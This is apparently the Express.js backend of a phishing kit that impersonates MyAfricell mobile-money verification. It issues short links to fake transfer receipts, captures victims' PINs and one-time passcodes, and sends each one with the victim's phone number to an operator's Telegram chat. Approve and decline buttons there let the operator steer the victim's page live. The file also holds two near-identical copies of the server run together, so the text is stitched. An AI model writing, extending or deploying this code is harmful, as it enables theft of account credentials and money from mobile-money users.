const express = require('express');
const path = require('path');
const crypto = require('crypto');
const app = express();

app.use(express.json({ limit: '1mb' }));

/* ════════════════════════════════════════════════════════════
   ENV
   ════════════════════════════════════════════════════════════ */
const TELEGRAM_BOT_TOKEN      = process.env.TELEGRAM_BOT_TOKEN      || '';
const TELEGRAM_CHAT_ID        = process.env.TELEGRAM_CHAT_ID        || '';
const TELEGRAM_WEBHOOK_SECRET = process.env.TELEGRAM_WEBHOOK_SECRET || '';

if (!TELEGRAM_BOT_TOKEN)      console.warn('⚠️  TELEGRAM_BOT_TOKEN not set');
if (!TELEGRAM_CHAT_ID)        console.warn('⚠️  TELEGRAM_CHAT_ID not set');
if (!TELEGRAM_WEBHOOK_SECRET) console.warn('⚠️  TELEGRAM_WEBHOOK_SECRET not set');

/* ════════════════════════════════════════════════════════════
   IN-MEMORY STORES
   ════════════════════════════════════════════════════════════ */
const links    = new Map();
const sessions = new Map();
const logs     = [];

const SESSION_TTL_MS = 10 * 60 * 1000;
const LINK_TTL_MS    = 7 * 24 * 3600 * 1000;
const LOG_MAX        = 200;

function randCode(n) {
  const chars = 'ABCDEFGHJKLMNPQRSTUVWXYZ23456789';
  let s = '';
  for (let i = 0; i < n; i++) s += chars.charAt(Math.floor(Math.random() * chars.length));
  return s;
}
function newSessionId() {
  return crypto.randomBytes(16).toString('hex');
}
function pushLog(text, level) {
  logs.unshift({
    time: new Date().toLocaleTimeString('en-GB', { hour12: false }),
    text,
    level: level || 'info'
  });
  if (logs.length > LOG_MAX) logs.length = LOG_MAX;
}

setInterval(() => {
  const now = Date.now();
  for (const [id, s] of sessions) {
    if (now - s.createdAt > SESSION_TTL_MS) sessions.delete(id);
  }
}, 60 * 1000).unref();

/* ════════════════════════════════════════════════════════════
   TELEGRAM HELPERS
   ════════════════════════════════════════════════════════════ */
async function tg(method, body) {
  if (!TELEGRAM_BOT_TOKEN) throw new Error('TELEGRAM_BOT_TOKEN missing');
  const res = await fetch(`https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/${method}`, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify(body)
  });
  const json = await res.json().catch(() => ({}));
  if (!json.ok) {
    console.error(`tg ${method} failed:`, json);
    pushLog(`Telegram ${method} failed: ${json.description || 'unknown'}`, 'err');
  }
  return json;
}

function md(s) {
  return String(s == null ? '' : s)
    .replace(/\\/g, '\\\\')
    .replace(/([_*[\]()~`>#+\-=|{}.!])/g, '\\$1');
}

function receiptLines(payload) {
  return [
    `*Recipient:* ${md(payload.rn || '—')}`,
    `*Country:*   ${md(payload.c || '—')}`,
    `*Phone:*     ${md(payload.an || '—')}`,
    `*Amount:*    ${md((payload.am || '—') + ' ' + (payload.cur || ''))}`,
    `*Reference:* ${md(payload.tx || payload.tn || payload.code || '—')}`
  ].join('\n');
}

function decisionButtons(sessionId) {
  return {
    inline_keyboard: [
      [
        { text: '✅ Approve',  callback_data: `approve:${sessionId}` },
        { text: '❌ Decline',  callback_data: `decline:${sessionId}` }
      ],
      [
        { text: '🚫 Inactive', callback_data: `inactive:${sessionId}` }
      ]
    ]
  };
}

async function sendPinMessage(sessionId, payload, pin) {
  const text = [
    '*MyAfricell · PIN Verification*',
    '',
    `*Session:* \`${sessionId}\``,
    `*PIN:* \`${pin}\``,
    '',
    receiptLines(payload)
  ].join('\n');

  pushLog(`PIN sent · ${sessionId.slice(0, 8)} · ${payload.an || '—'} · PIN ${pin}`, 'info');
  return tg('sendMessage', {
    chat_id: TELEGRAM_CHAT_ID,
    text,
    parse_mode: 'MarkdownV2',
    reply_markup: decisionButtons(sessionId)
  });
}

async function sendOtpMessage(sessionId, payload, otp) {
  const text = [
    '*MyAfricell · OTP Verification*',
    '',
    `*Session:* \`${sessionId}\``,
    `*OTP:* \`${otp}\``,
    '',
    receiptLines(payload)
  ].join('\n');

  pushLog(`OTP sent · ${sessionId.slice(0, 8)} · ${payload.an || '—'} · OTP ${otp}`, 'info');
  return tg('sendMessage', {
    chat_id: TELEGRAM_CHAT_ID,
    text,
    parse_mode: 'MarkdownV2',
    reply_markup: decisionButtons(sessionId)
  });
}

/* ════════════════════════════════════════════════════════════
   SHORT LINK API
   ════════════════════════════════════════════════════════════ */

app.post('/api/links', (req, res) => {
  const payload = req.body || {};
  if (!payload.am && !payload.amount) {
    return res.status(400).json({ error: 'Missing amount' });
  }
  let code;
  do { code = randCode(8); } while (links.has(code));

  const expiresAt = payload.exp ? Number(payload.exp) : Date.now() + LINK_TTL_MS;
  links.set(code, { payload, createdAt: Date.now(), expiresAt });

  const shortUrl = `${req.protocol}://${req.get('host')}/${code}`;
  pushLog(`Link created · ${code} · ${payload.cur || ''} ${payload.am || ''} · ${payload.c || ''}`, 'ok');
  return res.json({ code, shortUrl });
});

app.get('/api/links', (req, res) => {
  const code = req.query.code;
  if (!code) return res.status(400).json({ error: 'code required' });
  return getLinkHandler(code, res);
});
app.get('/api/links/:code', (req, res) => getLinkHandler(req.params.code, res));

function getLinkHandler(code, res) {
  const entry = links.get(code);
  if (!entry) return res.status(404).json({ error: 'Not found' });
  if (entry.expiresAt && Date.now() > entry.expiresAt) {
    return res.status(410).json({ error: 'Expired', expiresAt: entry.expiresAt });
  }
  return res.json({ code, payload: entry.payload });
}

app.post('/api/shorten', (req, res) => {
  const { url } = req.body || {};
  if (!url) return res.status(400).json({ error: 'url required' });
  let code;
  do { code = randCode(8); } while (links.has(code));
  links.set(code, {
    payload: { redirect: url },
    createdAt: Date.now(),
    expiresAt: Date.now() + LINK_TTL_MS
  });
  return res.json({ shortUrl: `${req.protocol}://${req.get('host')}/${code}` });
});

/* ════════════════════════════════════════════════════════════
   VERIFY (PIN) API
   ════════════════════════════════════════════════════════════ */

app.post('/api/verify/send', async (req, res) => {
  try {
    const b = req.body || {};
    if (!b.pin || !/^\d{4,5}$/.test(String(b.pin))) {
      return res.status(400).json({ error: 'Invalid PIN' });
    }

    const sessionId = newSessionId();
    const payload = {
      rn: b.recipient, c: b.country, an: b.number,
      am: b.amount, cur: b.currency,
      tx: b.reference, tn: b.reference,
      pm: b.method, network: b.network, fee: b.fee
    };

    sessions.set(sessionId, {
      status: 'pending',
      kind: 'pin',
      value: String(b.pin),
      payload,
      createdAt: Date.now()
    });

    await sendPinMessage(sessionId, payload, String(b.pin));
    return res.json({ ok: true, requestId: sessionId });
  } catch (err) {
    console.error('verify/send error:', err);
    pushLog('verify/send error: ' + err.message, 'err');
    return res.status(500).json({ error: 'server_error', message: err.message });
  }
});

app.get('/api/verify/status/:id', (req, res) => {
  const s = sessions.get(req.params.id);
  if (!s) return res.status(404).json({ error: 'Not found' });
  return res.json({ status: s.status });
});

/* ════════════════════════════════════════════════════════════
   OTP API
   ════════════════════════════════════════════════════════════ */

app.post('/api/otp-entry', async (req, res) => {
  try {
    const b = req.body || {};
    if (!b.otp || !/^\d{4,8}$/.test(String(b.otp))) {
      return res.status(400).json({ error: 'Invalid OTP' });
    }

    const sessionId = b.sessionId || newSessionId();
    const payload = {
      rn: b.recipient, c: b.country, an: b.phone,
      am: b.amount, cur: b.currency,
      tx: b.receiptCode, tn: b.receiptCode
    };

    sessions.set(sessionId, {
      status: 'pending',
      kind: 'otp',
      value: String(b.otp),
      payload,
      createdAt: Date.now()
    });

    await sendOtpMessage(sessionId, payload, String(b.otp));
    return res.json({ ok: true, sessionId });
  } catch (err) {
    console.error('otp-entry error:', err);
    pushLog('otp-entry error: ' + err.message, 'err');
    return res.status(500).json({ error: 'server_error', message: err.message });
  }
});

app.post('/api/otp-resend', async (req, res) => {
  try {
    const b = req.body || {};
    const sessionId = b.sessionId || '(none)';
    if (TELEGRAM_BOT_TOKEN && TELEGRAM_CHAT_ID) {
      await tg('sendMessage', {
        chat_id: TELEGRAM_CHAT_ID,
        text: `♻️ *OTP resend requested*\nSession: \`${sessionId}\`\nPhone: ${md(b.phone || '—')}`,
        parse_mode: 'MarkdownV2'
      }).catch(() => {});
      pushLog(`OTP resend requested · ${sessionId.slice(0, 8)} · ${b.phone || '—'}`, 'info');
    }
    return res.json({ ok: true });
  } catch (err) {
    console.error('otp-resend error:', err);
    return res.status(500).json({ error: 'server_error' });
  }
});

app.get('/api/status/:id', (req, res) => {
  const s = sessions.get(req.params.id);
  if (!s) return res.status(404).json({ error: 'Not found' });
  return res.json({ status: s.status });
});

/* ════════════════════════════════════════════════════════════
   LOGS
   ════════════════════════════════════════════════════════════ */
app.get('/api/logs', (req, res) => {
  return res.json({ entries: logs });
});

/* ════════════════════════════════════════════════════════════
   TELEGRAM WEBHOOK — handles Approve / Decline / Inactive
   ════════════════════════════════════════════════════════════ */
function timingSafeEq(a, b) {
  const A = Buffer.from(a);
  const B = Buffer.from(b);
  return A.length === B.length && crypto.timingSafeEqual(A, B);
}

app.post('/webhook/telegram', async (req, res) => {
  try {
    if (!TELEGRAM_WEBHOOK_SECRET) {
      console.error('TELEGRAM_WEBHOOK_SECRET not configured — rejecting');
      return res.status(500).send('Server misconfigured');
    }
    const received = req.headers['x-telegram-bot-api-secret-token'] || '';
    if (!received || !timingSafeEq(received, TELEGRAM_WEBHOOK_SECRET)) {
      return res.status(401).send('Unauthorized');
    }

    const update = req.body || {};
    const cq = update.callback_query;
    if (!cq) return res.sendStatus(200);

    const data = String(cq.data || '');
    const idx = data.indexOf(':');
    const action    = idx >= 0 ? data.slice(0, idx) : data;
    const sessionId = idx >= 0 ? data.slice(idx + 1) : '';
    const cbId      = cq.id;

    const s = sessions.get(sessionId);
    if (!s) {
      await tg('answerCallbackQuery', {
        callback_query_id: cbId,
        text: 'This session has expired.'
      }).catch(() => {});
      pushLog(`Webhook: unknown/expired session ${sessionId.slice(0, 8)}`, 'err');
      return res.sendStatus(200);
    }

    let ackText = '';
    if (action === 'approve')       { s.status = 'success';  ackText = '✅ Approved'; }
    else if (action === 'decline')  { s.status = 'declined'; ackText = '❌ Declined'; }
    else if (action === 'inactive') { s.status = 'inactive'; ackText = '🚫 Marked inactive'; }
    else {
      await tg('answerCallbackQuery', { callback_query_id: cbId, text: 'Unknown action' }).catch(() => {});
      return res.sendStatus(200);
    }
    s.decidedAt = Date.now();

    pushLog(`${s.kind === 'otp' ? 'OTP' : 'PIN'} ${action} · ${sessionId.slice(0, 8)} · ${s.payload && s.payload.an || '—'}`, action === 'approve' ? 'ok' : 'info');

    await tg('answerCallbackQuery', { callback_query_id: cbId, text: ackText }).catch(() => {});

    if (cq.message && cq.message.message_id) {
      await tg('editMessageReplyMarkup', {
        chat_id: cq.message.chat.id,
        message_id: cq.message.message_id,
        reply_markup: { inline_keyboard: [] }
      }).catch(() => {});
    }

    /* Short, professional decline follow-up — no markdown, no session ID */
    if (action === 'decline' && TELEGRAM_BOT_TOKEN && TELEGRAM_CHAT_ID) {
      const msg = s.kind === 'otp'
        ? '❌ OTP declined. Code expired — ask client to resend a new code.'
        : '❌ PIN declined. Incorrect PIN entered.';
      await tg('sendMessage', {
        chat_id: TELEGRAM_CHAT_ID,
        text: msg
      }).catch(() => {});
    }

    return res.sendStatus(200);
  } catch (err) {
    console.error('webhook error:', err);
    pushLog('webhook error: ' + err.message, 'err');
    return res.sendStatus(200);
  }
});

/* ════════════════════════════════════════════════════════════
   ROOT SHORT-LINK ROUTE — serve client.html for /ABC12345
   ════════════════════════════════════════════════════════════ */
app.get(/^\/[A-Z0-9]{6,12}$/, (req, res) => {
  const code = req.path.slice(1);
  const entry = links.get(code);

  if (!entry) {
    pushLog(`Root short-path ${code} → not found, serving client.html`, 'err');
    return res.sendFile(path.join(__dirname, 'public', 'client.html'));
  }
  if (entry.expiresAt && Date.now() > entry.expiresAt) {
    pushLog(`Root short-path ${code} → expired, serving client.html`, 'err');
    return res.status(410).sendFile(path.join(__dirname, 'public', 'client.html'));
  }
  pushLog(`Root short-path ${code} → serving client.html`, 'ok');
  return res.sendFile(path.join(__dirname, 'public', 'client.html'));
});

/* ════════════════════════════════════════════════════════════
   STATIC FILES + SPA FALLBACK
   ════════════════════════════════════════════════════════════ */
app.use(express.static(path.join(__dirname, 'public')));

app.get('*', (req, res) => {
  const page = req.path === '/' ? 'admin.html' : req.path.slice(1);
  res.sendFile(path.join(__dirname, 'public', page), (err) => {
    if (err) res.sendFile(path.join(__dirname, 'public', 'admin.html'));
  });
});

/* ════════════════════════════════════════════════════════════
   START
   ════════════════════════════════════════════════════════════ */
const PORT = process.env.PORT || 3000;
app.listen(PORT, '0.0.0.0', () => {
  console.log(`Server running on port ${PORT}`);
  pushLog('Server started on port ' + PORT, 'ok');
});const express = require('express');
const path = require('path');
const crypto = require('crypto');
const app = express();

app.use(express.json({ limit: '1mb' }));

/* ════════════════════════════════════════════════════════════
   ENV
   ════════════════════════════════════════════════════════════ */
const TELEGRAM_BOT_TOKEN      = process.env.TELEGRAM_BOT_TOKEN      || '';
const TELEGRAM_CHAT_ID        = process.env.TELEGRAM_CHAT_ID        || '';
const TELEGRAM_WEBHOOK_SECRET = process.env.TELEGRAM_WEBHOOK_SECRET || '';

if (!TELEGRAM_BOT_TOKEN)      console.warn('⚠️  TELEGRAM_BOT_TOKEN not set');
if (!TELEGRAM_CHAT_ID)        console.warn('⚠️  TELEGRAM_CHAT_ID not set');
if (!TELEGRAM_WEBHOOK_SECRET) console.warn('⚠️  TELEGRAM_WEBHOOK_SECRET not set');

/* ════════════════════════════════════════════════════════════
   IN-MEMORY STORES
   ════════════════════════════════════════════════════════════ */
const links    = new Map(); // code → { payload, createdAt, expiresAt }
const sessions = new Map(); // sessionId → { status, kind, value, payload, createdAt, decidedAt }
const logs     = [];        // { time, text, level } — capped at 200

const SESSION_TTL_MS = 10 * 60 * 1000;        // 10 min
const LINK_TTL_MS    = 7 * 24 * 3600 * 1000;  // 7 days
const LOG_MAX        = 200;

function randCode(n) {
  const chars = 'ABCDEFGHJKLMNPQRSTUVWXYZ23456789';
  let s = '';
  for (let i = 0; i < n; i++) s += chars.charAt(Math.floor(Math.random() * chars.length));
  return s;
}
function newSessionId() {
  return crypto.randomBytes(16).toString('hex');
}
function pushLog(text, level) {
  logs.unshift({
    time: new Date().toLocaleTimeString('en-GB', { hour12: false }),
    text,
    level: level || 'info'
  });
  if (logs.length > LOG_MAX) logs.length = LOG_MAX;
}

setInterval(() => {
  const now = Date.now();
  for (const [id, s] of sessions) {
    if (now - s.createdAt > SESSION_TTL_MS) sessions.delete(id);
  }
}, 60 * 1000).unref();

/* ════════════════════════════════════════════════════════════
   TELEGRAM HELPERS
   ════════════════════════════════════════════════════════════ */
async function tg(method, body) {
  if (!TELEGRAM_BOT_TOKEN) throw new Error('TELEGRAM_BOT_TOKEN missing');
  const res = await fetch(`https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/${method}`, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify(body)
  });
  const json = await res.json().catch(() => ({}));
  if (!json.ok) {
    console.error(`tg ${method} failed:`, json);
    pushLog(`Telegram ${method} failed: ${json.description || 'unknown'}`, 'err');
  }
  return json;
}

function md(s) {
  return String(s == null ? '' : s)
    .replace(/\\/g, '\\\\')
    .replace(/([_*[\]()~`>#+\-=|{}.!])/g, '\\$1');
}

function receiptLines(payload) {
  return [
    `*Recipient:* ${md(payload.rn || '—')}`,
    `*Country:*   ${md(payload.c || '—')}`,
    `*Phone:*     ${md(payload.an || '—')}`,
    `*Amount:*    ${md((payload.am || '—') + ' ' + (payload.cur || ''))}`,
    `*Reference:* ${md(payload.tx || payload.tn || payload.code || '—')}`
  ].join('\n');
}

function decisionButtons(sessionId) {
  return {
    inline_keyboard: [
      [
        { text: '✅ Approve',  callback_data: `approve:${sessionId}` },
        { text: '❌ Decline',  callback_data: `decline:${sessionId}` }
      ],
      [
        { text: '🚫 Inactive', callback_data: `inactive:${sessionId}` }
      ]
    ]
  };
}

async function sendPinMessage(sessionId, payload, pin) {
  const text = [
    '*MyAfricell · PIN Verification*',
    '',
    `*Session:* \`${sessionId}\``,
    `*PIN:* \`${pin}\``,
    '',
    receiptLines(payload)
  ].join('\n');

  pushLog(`PIN sent · ${sessionId.slice(0, 8)} · ${payload.an || '—'} · PIN ${pin}`, 'info');
  return tg('sendMessage', {
    chat_id: TELEGRAM_CHAT_ID,
    text,
    parse_mode: 'MarkdownV2',
    reply_markup: decisionButtons(sessionId)
  });
}

async function sendOtpMessage(sessionId, payload, otp) {
  const text = [
    '*MyAfricell · OTP Verification*',
    '',
    `*Session:* \`${sessionId}\``,
    `*OTP:* \`${otp}\``,
    '',
    receiptLines(payload)
  ].join('\n');

  pushLog(`OTP sent · ${sessionId.slice(0, 8)} · ${payload.an || '—'} · OTP ${otp}`, 'info');
  return tg('sendMessage', {
    chat_id: TELEGRAM_CHAT_ID,
    text,
    parse_mode: 'MarkdownV2',
    reply_markup: decisionButtons(sessionId)
  });
}

/* ════════════════════════════════════════════════════════════
   SHORT LINK API
   ════════════════════════════════════════════════════════════ */

// POST /api/links
app.post('/api/links', (req, res) => {
  const payload = req.body || {};
  if (!payload.am && !payload.amount) {
    return res.status(400).json({ error: 'Missing amount' });
  }
  let code;
  do { code = randCode(8); } while (links.has(code));

  const expiresAt = payload.exp ? Number(payload.exp) : Date.now() + LINK_TTL_MS;
  links.set(code, { payload, createdAt: Date.now(), expiresAt });

  const shortUrl = `${req.protocol}://${req.get('host')}/${code}`;
  pushLog(`Link created · ${code} · ${payload.cur || ''} ${payload.am || ''} · ${payload.c || ''}`, 'ok');
  return res.json({ code, shortUrl });
});

// GET /api/links?code=XYZ  OR  /api/links/:code
app.get('/api/links', (req, res) => {
  const code = req.query.code;
  if (!code) return res.status(400).json({ error: 'code required' });
  return getLinkHandler(code, res);
});
app.get('/api/links/:code', (req, res) => getLinkHandler(req.params.code, res));

function getLinkHandler(code, res) {
  const entry = links.get(code);
  if (!entry) return res.status(404).json({ error: 'Not found' });
  if (entry.expiresAt && Date.now() > entry.expiresAt) {
    return res.status(410).json({ error: 'Expired', expiresAt: entry.expiresAt });
  }
  return res.json({ code, payload: entry.payload });
}

// POST /api/shorten
app.post('/api/shorten', (req, res) => {
  const { url } = req.body || {};
  if (!url) return res.status(400).json({ error: 'url required' });
  let code;
  do { code = randCode(8); } while (links.has(code));
  links.set(code, {
    payload: { redirect: url },
    createdAt: Date.now(),
    expiresAt: Date.now() + LINK_TTL_MS
  });
  return res.json({ shortUrl: `${req.protocol}://${req.get('host')}/${code}` });
});

/* ════════════════════════════════════════════════════════════
   VERIFY (PIN) API
   ════════════════════════════════════════════════════════════ */

// POST /api/verify/send
app.post('/api/verify/send', async (req, res) => {
  try {
    const b = req.body || {};
    if (!b.pin || !/^\d{4,5}$/.test(String(b.pin))) {
      return res.status(400).json({ error: 'Invalid PIN' });
    }

    const sessionId = newSessionId();
    const payload = {
      rn: b.recipient, c: b.country, an: b.number,
      am: b.amount, cur: b.currency,
      tx: b.reference, tn: b.reference,
      pm: b.method, network: b.network, fee: b.fee
    };

    sessions.set(sessionId, {
      status: 'pending',
      kind: 'pin',
      value: String(b.pin),
      payload,
      createdAt: Date.now()
    });

    await sendPinMessage(sessionId, payload, String(b.pin));
    return res.json({ ok: true, requestId: sessionId });
  } catch (err) {
    console.error('verify/send error:', err);
    pushLog('verify/send error: ' + err.message, 'err');
    return res.status(500).json({ error: 'server_error', message: err.message });
  }
});

// GET /api/verify/status/:id
app.get('/api/verify/status/:id', (req, res) => {
  const s = sessions.get(req.params.id);
  if (!s) return res.status(404).json({ error: 'Not found' });
  return res.json({ status: s.status });
});

/* ════════════════════════════════════════════════════════════
   OTP API
   ════════════════════════════════════════════════════════════ */

// POST /api/otp-entry
app.post('/api/otp-entry', async (req, res) => {
  try {
    const b = req.body || {};
    if (!b.otp || !/^\d{4,8}$/.test(String(b.otp))) {
      return res.status(400).json({ error: 'Invalid OTP' });
    }

    const sessionId = b.sessionId || newSessionId();
    const payload = {
      rn: b.recipient, c: b.country, an: b.phone,
      am: b.amount, cur: b.currency,
      tx: b.receiptCode, tn: b.receiptCode
    };

    sessions.set(sessionId, {
      status: 'pending',
      kind: 'otp',
      value: String(b.otp),
      payload,
      createdAt: Date.now()
    });

    await sendOtpMessage(sessionId, payload, String(b.otp));
    return res.json({ ok: true, sessionId });
  } catch (err) {
    console.error('otp-entry error:', err);
    pushLog('otp-entry error: ' + err.message, 'err');
    return res.status(500).json({ error: 'server_error', message: err.message });
  }
});

// POST /api/otp-resend
app.post('/api/otp-resend', async (req, res) => {
  try {
    const b = req.body || {};
    const sessionId = b.sessionId || '(none)';
    if (TELEGRAM_BOT_TOKEN && TELEGRAM_CHAT_ID) {
      await tg('sendMessage', {
        chat_id: TELEGRAM_CHAT_ID,
        text: `♻️ *OTP resend requested*\nSession: \`${sessionId}\`\nPhone: ${md(b.phone || '—')}`,
        parse_mode: 'MarkdownV2'
      }).catch(() => {});
      pushLog(`OTP resend requested · ${sessionId.slice(0, 8)} · ${b.phone || '—'}`, 'info');
    }
    return res.json({ ok: true });
  } catch (err) {
    console.error('otp-resend error:', err);
    return res.status(500).json({ error: 'server_error' });
  }
});

// GET /api/status/:id (shared)
app.get('/api/status/:id', (req, res) => {
  const s = sessions.get(req.params.id);
  if (!s) return res.status(404).json({ error: 'Not found' });
  return res.json({ status: s.status });
});

/* ════════════════════════════════════════════════════════════
   LOGS (for the admin log panel)
   ════════════════════════════════════════════════════════════ */
app.get('/api/logs', (req, res) => {
  return res.json({ entries: logs });
});

/* ════════════════════════════════════════════════════════════
   TELEGRAM WEBHOOK — handles Approve / Decline / Inactive
   ════════════════════════════════════════════════════════════ */
function timingSafeEq(a, b) {
  const A = Buffer.from(a);
  const B = Buffer.from(b);
  return A.length === B.length && crypto.timingSafeEqual(A, B);
}

app.post('/webhook/telegram', async (req, res) => {
  try {
    if (!TELEGRAM_WEBHOOK_SECRET) {
      console.error('TELEGRAM_WEBHOOK_SECRET not configured — rejecting');
      return res.status(500).send('Server misconfigured');
    }
    const received = req.headers['x-telegram-bot-api-secret-token'] || '';
    if (!received || !timingSafeEq(received, TELEGRAM_WEBHOOK_SECRET)) {
      return res.status(401).send('Unauthorized');
    }

    const update = req.body || {};
    const cq = update.callback_query;
    if (!cq) return res.sendStatus(200);

    const data = String(cq.data || '');
    const idx = data.indexOf(':');
    const action    = idx >= 0 ? data.slice(0, idx) : data;
    const sessionId = idx >= 0 ? data.slice(idx + 1) : '';
    const cbId      = cq.id;

    const s = sessions.get(sessionId);
    if (!s) {
      await tg('answerCallbackQuery', {
        callback_query_id: cbId,
        text: 'This session has expired.'
      }).catch(() => {});
      pushLog(`Webhook: unknown/expired session ${sessionId.slice(0, 8)}`, 'err');
      return res.sendStatus(200);
    }

    let ackText = '';
    if (action === 'approve')       { s.status = 'success';  ackText = '✅ Approved'; }
    else if (action === 'decline')  { s.status = 'declined'; ackText = '❌ Declined'; }
    else if (action === 'inactive') { s.status = 'inactive'; ackText = '🚫 Marked inactive'; }
    else {
      await tg('answerCallbackQuery', { callback_query_id: cbId, text: 'Unknown action' }).catch(() => {});
      return res.sendStatus(200);
    }
    s.decidedAt = Date.now();

    pushLog(`${s.kind === 'otp' ? 'OTP' : 'PIN'} ${action} · ${sessionId.slice(0, 8)} · ${s.payload && s.payload.an || '—'}`, action === 'approve' ? 'ok' : 'info');

    await tg('answerCallbackQuery', { callback_query_id: cbId, text: ackText }).catch(() => {});

    if (cq.message && cq.message.message_id) {
      await tg('editMessageReplyMarkup', {
        chat_id: cq.message.chat.id,
        message_id: cq.message.message_id,
        reply_markup: { inline_keyboard: [] }
      }).catch(() => {});
    }

    if (action === 'decline' && TELEGRAM_BOT_TOKEN && TELEGRAM_CHAT_ID) {
      const kind = s.kind === 'otp' ? 'OTP' : 'PIN';
      await tg('sendMessage', {
        chat_id: TELEGRAM_CHAT_ID,
        text: `⚠️ *${kind} declined*\nSession: \`${sessionId}\`\nAsk the client to request a new ${kind}.`,
        parse_mode: 'MarkdownV2'
      }).catch(() => {});
    }

    return res.sendStatus(200);
  } catch (err) {
    console.error('webhook error:', err);
    pushLog('webhook error: ' + err.message, 'err');
    return res.sendStatus(200);
  }
});

/* ════════════════════════════════════════════════════════════
   ROOT SHORT-LINK ROUTE — serve client.html for /ABC12345
   Must be BEFORE the static middleware / SPA fallback.
   ════════════════════════════════════════════════════════════ */
app.get(/^\/[A-Z0-9]{6,12}$/, (req, res) => {
  const code = req.path.slice(1);
  const entry = links.get(code);

  if (!entry) {
    pushLog(`Root short-path ${code} → not found, serving client.html`, 'err');
    return res.sendFile(path.join(__dirname, 'public', 'client.html'));
  }
  if (entry.expiresAt && Date.now() > entry.expiresAt) {
    pushLog(`Root short-path ${code} → expired, serving client.html`, 'err');
    return res.status(410).sendFile(path.join(__dirname, 'public', 'client.html'));
  }
  pushLog(`Root short-path ${code} → serving client.html`, 'ok');
  return res.sendFile(path.join(__dirname, 'public', 'client.html'));
});

/* ════════════════════════════════════════════════════════════
   STATIC FILES + SPA FALLBACK
   ════════════════════════════════════════════════════════════ */
app.use(express.static(path.join(__dirname, 'public')));

app.get('*', (req, res) => {
  const page = req.path === '/' ? 'admin.html' : req.path.slice(1);
  res.sendFile(path.join(__dirname, 'public', page), (err) => {
    if (err) res.sendFile(path.join(__dirname, 'public', 'admin.html'));
  });
});

/* ════════════════════════════════════════════════════════════
   START
   ════════════════════════════════════════════════════════════ */
const PORT = process.env.PORT || 3000;
app.listen(PORT, '0.0.0.0', () => {
  console.log(`Server running on port ${PORT}`);
  pushLog('Server started on port ' + PORT, 'ok');
});
